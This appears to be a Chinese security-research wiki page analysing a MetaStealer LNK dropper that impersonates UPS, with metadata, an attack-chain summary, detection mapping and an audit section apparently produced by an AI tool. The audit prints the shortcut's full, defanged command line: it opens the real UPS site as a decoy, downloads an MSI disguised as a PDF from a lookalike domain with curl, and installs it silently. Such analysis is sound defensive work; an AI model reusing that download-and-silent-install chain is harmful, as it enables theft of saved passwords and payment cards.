---
title: "Windows 2025-12 MetaStealer 仿冒 UPS 物流域名双扩展名 LNK README.pdf.lnk（upsinfo2025.com + Edge 图标实样）"
type: sample-analysis
track: 其他用户行为诱骗
platform: Windows
family: "MetaStealer-UPS-LNK"
sha256: 77422ac543b931046bc124864c2f9dbc0e132c65501f792135a4b7eefa1025cb
first_seen: "2025-12-15"
source_pool: live_malwarebazaar
sample_on_disk: true
local_sample_path: "C:\\my_huawei\\端安全检测智能体\\诱骗类调研wiki\\corpus\\samples\\unpacked\\77422ac543b93104\\77422ac543b931046bc124864c2f9dbc0e132c65501f792135a4b7eefa1025cb.lnk"
local_archive_path: "C:\\my_huawei\\端安全检测智能体\\诱骗类调研wiki\\corpus\\samples\\raw\\77422ac543b931046bc124864c2f9dbc0e132c65501f792135a4b7eefa1025cb.zip"
parent_page: "wiki/[其他用户行为诱骗] Other User-Action Deception/[总览] 其他用户行为诱骗样本清单（非权限且非密码框类社工投递）.md"
attack_surface: ["Windows-LNK-Command-Execution", "curl-msiexec-silent-install"]
coercion_mechanisms: ["ups-logistics-brand-masquerade", "legit-ups-site-decoy-launch"]
evasion_techniques: ["relative-path-cmd-execution", "pdf-extension-masquerade", "msiexec-quiet-install"]
solvable_layers: ["SG", "HSDR", "3B-Agent"]
analyzed_at: "2026-12-07"
parent_event: "wiki/[其他用户行为诱骗] Other User-Action Deception/[总览] 其他用户行为诱骗样本清单（非权限且非密码框类社工投递）.md"
deception_subtype: silent_infostealer_dropper
analysis_depth: deep_byte_verified
audit_verified_by: "claude-code/volcengine-deepseek-v4.1-flash"
audit_verdict: RECLASSIFY_SUBTRACK
audit_date: 2026-12-07
---
# Windows 2025-12 MetaStealer 仿冒 UPS 物流域名双扩展名 LNK README.pdf.lnk（upsinfo2025.com + Edge 图标实样）

## 1. 样本档案与本地落盘索引

| 字段 | 实测核验值 |
| :--- | :--- |
| **SHA-256（解包实样）** | `77422ac543b931046bc124864c2f9dbc0e132c65501f792135a4b7eefa1025cb` |
| **归档 SHA-256（MalwareBazaar）** | `77422ac543b931046bc124864c2f9dbc0e132c65501f792135a4b7eefa1025cb` |
| **原始文件名 / 类型** | `README.pdf.lnk` / `lnk`（`2,969` B） |
| **所属赛道 / 平台 / 家族** | `密码框诱导` / `Windows` / `MetaStealer-UPS-LNK` |
| **首次捕获日期 / 情报标签** | `2025-12-15` / `lnk, metastealer` |
| **本地解包实样路径** | [77422ac543b931046bc124864c2f9dbc0e132c65501f792135a4b7eefa1025cb.lnk](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/unpacked/77422ac543b93104/77422ac543b931046bc124864c2f9dbc0e132c65501f792135a4b7eefa1025cb.lnk) (`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\unpacked\77422ac543b93104\77422ac543b931046bc124864c2f9dbc0e132c65501f792135a4b7eefa1025cb.lnk`) |
| **本地原始加密归档路径** | [77422ac543b931046bc124864c2f9dbc0e132c65501f792135a4b7eefa1025cb.zip](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/raw/77422ac543b931046bc124864c2f9dbc0e132c65501f792135a4b7eefa1025cb.zip) (`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\raw\77422ac543b931046bc124864c2f9dbc0e132c65501f792135a4b7eefa1025cb.zip`) |
| **挂载父页面** | [[[事件] CoGUI中文背景钓鱼套件仿冒DHL等66品牌万余域名套取卡密]] |

## 2. 实样深度逆向摘要

2025-12-15 捕获的仿冒国际物流巨头 **UPS** 的 **`MetaStealer` 双扩展名快捷方式 `README.pdf.lnk`**（2,969 字节，图标伪装 `msedge.exe`，编译机主机名指纹 `desktop-gm3ka0f`）。样本通过相对路径 `..\..\..\Windows\System32\cmd.exe` 访问仿冒域名 **`hxxps://upsinfo2025[.]com/download/dvmw[.]pdf`** 展示掩护运单并后台投放 `MetaStealer`，与 10 月末同构建主机（`desktop-gm3ka0f`）生成的仿 AnyDesk 变种 `7e842508` 形成跨月同源实证。

## 3. 二进制 / 静态结构硬证据

- **载体格式与大小**：`lnk` / `2,969` 字节
- **文件头魔数**：`0x4c000000`
- **提取网络指标（已去活）**：`hxxps://upsinfo2025[.]com/download/dvmw[.]pdf, hxxps://www[.]ups[.]com`
- 跨月同机构建指纹实证：LNK 内部跟踪块暴露构建主机名 **`desktop-gm3ka0f`**（与 2025-10-29 `anydesck[.]net` 变种 `7e842508` 完全一致），印证同一团伙跨品牌批量产线。

## 4. 真实诱导与攻击链还原

冒充 UPS 快递异常处理通知发送含 `README.pdf.lnk` 压缩包 -> 双击经 `cmd.exe` 拉取 `upsinfo2025[.]com` 掩护 PDF 并执行 `MetaStealer` -> 窃取浏览器保存密码与支付卡信息。

## 5. 四层端侧检测架构可解决性映射（`SG` / `HSDR` / `page-tagger` / `3B-Agent`）

- **可覆盖检测层**：`SG + HSDR + 3B-Agent`
- **分层拦截落点与评审支撑**：`SG` 针对 `.pdf.lnk` 双扩展名 + Edge 图标 + `cmd.exe` 外链下载静态 100% 判黑；`HSDR` 阻断 `cmd.exe` 落地未知窃密体。

---

<!-- CLAUDE_AUDIT_START -->
## 独立字节实证复核与静态边界（离线审计）

- **审计引擎与模型**：本地 Claude Code (`volcengine/deepseek-v4.1-flash`) · 零信任本地字节核验
- **复核结论**：`RECLASSIFY_SUBTRACK`（置信度：`high`）
- **细分诱骗子类 (`deception_subtype`)**：`silent_infostealer_dropper`
- **静态分析深度 (`analysis_depth`)**：`deep_byte_verified`
- **诚实可解层级 (`solvable_layers`)**：`SG, HSDR, 3B-Agent` — LNK 内嵌明文 cmd 命令行、仿冒域名 upsInfo 与 curl/msiexec 完整执行链，静态文本与规则层可直接覆盖，故保留 SG。
- **落盘二进制精确校验**：`SHA-256 = 77422ac543b931046bc124864c2f9dbc0e132c65501f792135a4b7eefa1025cb` · [本地样本直达](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/77422ac543b93104/77422ac543b931046bc124864c2f9dbc0e132c65501f792135a4b7eefa1025cb.lnk)

**实证复核摘要**：该 LNK 以 System32 相对路径调用 cmd，/k 先启动 msedge 打开正版 UPS 官网制造常规物流页面观感，随即由 curl 从仿冒域名 upsinfo2025[.]com 下载后缀伪装为 .pdf 的 MSI 安装包，最终以 msiexec /qn 静默安装。全链无任何假密码弹窗、网页登录框或银行覆盖层，属典型静默信息窃取器投递器，应自“密码框诱导”改归 silent_infostealer_dropper 子赛道。样本仅 2,969 字节且命令行全明文，静态可深验并已覆盖全部关键执行字节。

**本地磁盘实测证据锚点**：
- LNK 参数字符串实测为 `%comspec% /k start msedge hxxps://www[.]ups[.]com & curl -sLo %TEMP%\bosfortuy[.]ms hxxps://upsinfo2025[.]com/download/dvmw[.]pdf & msiexec /i %TEMP%\bosfortuy[.]ms /qn`，先打开正版 UPS 官网作视觉掩护，再由仿冒域名拉取载荷。
- 下载 URL 以 `.pdf` 结尾伪装，实际落盘为 `%TEMP%\bosfortuy[.]ms`，随后由 `msiexec /qn` 无界面静默安装，构成完整的 LNK→curl→MSI 投递链。
- lnk_u16 中同时出现相对路径 `![.][.][.][.]\[.][.][.][.]\[.][.][.][.]\Windows\System32\cmd[.]exe` 与工作目录 `C:\Windows\System32`，证实通过相对路径调用系统解释器；文件体积仅 2,969 字节。

**自查纠偏记录（较旧版报告修正项）**：
- 原 MD 标题与元数据声称原始文件名 README.pdf.lnk 及“双扩展名”诱饵，ground_truth 仅记录哈希命名的 .lnk，原始投放文件名不可验证。
- 标题所称“Edge 图标实样”仅见 %ProgramFiles%\Microsoft\Edge\Application\msedge.exe 路径引用，未在取证字节中留存独立图标资源。
- 原 MD 归入“密码框诱导”赛道，但实测字节中不存在任何假密码弹窗、网页登录框或银行覆盖层，属静默投递链。
<!-- CLAUDE_AUDIT_END -->
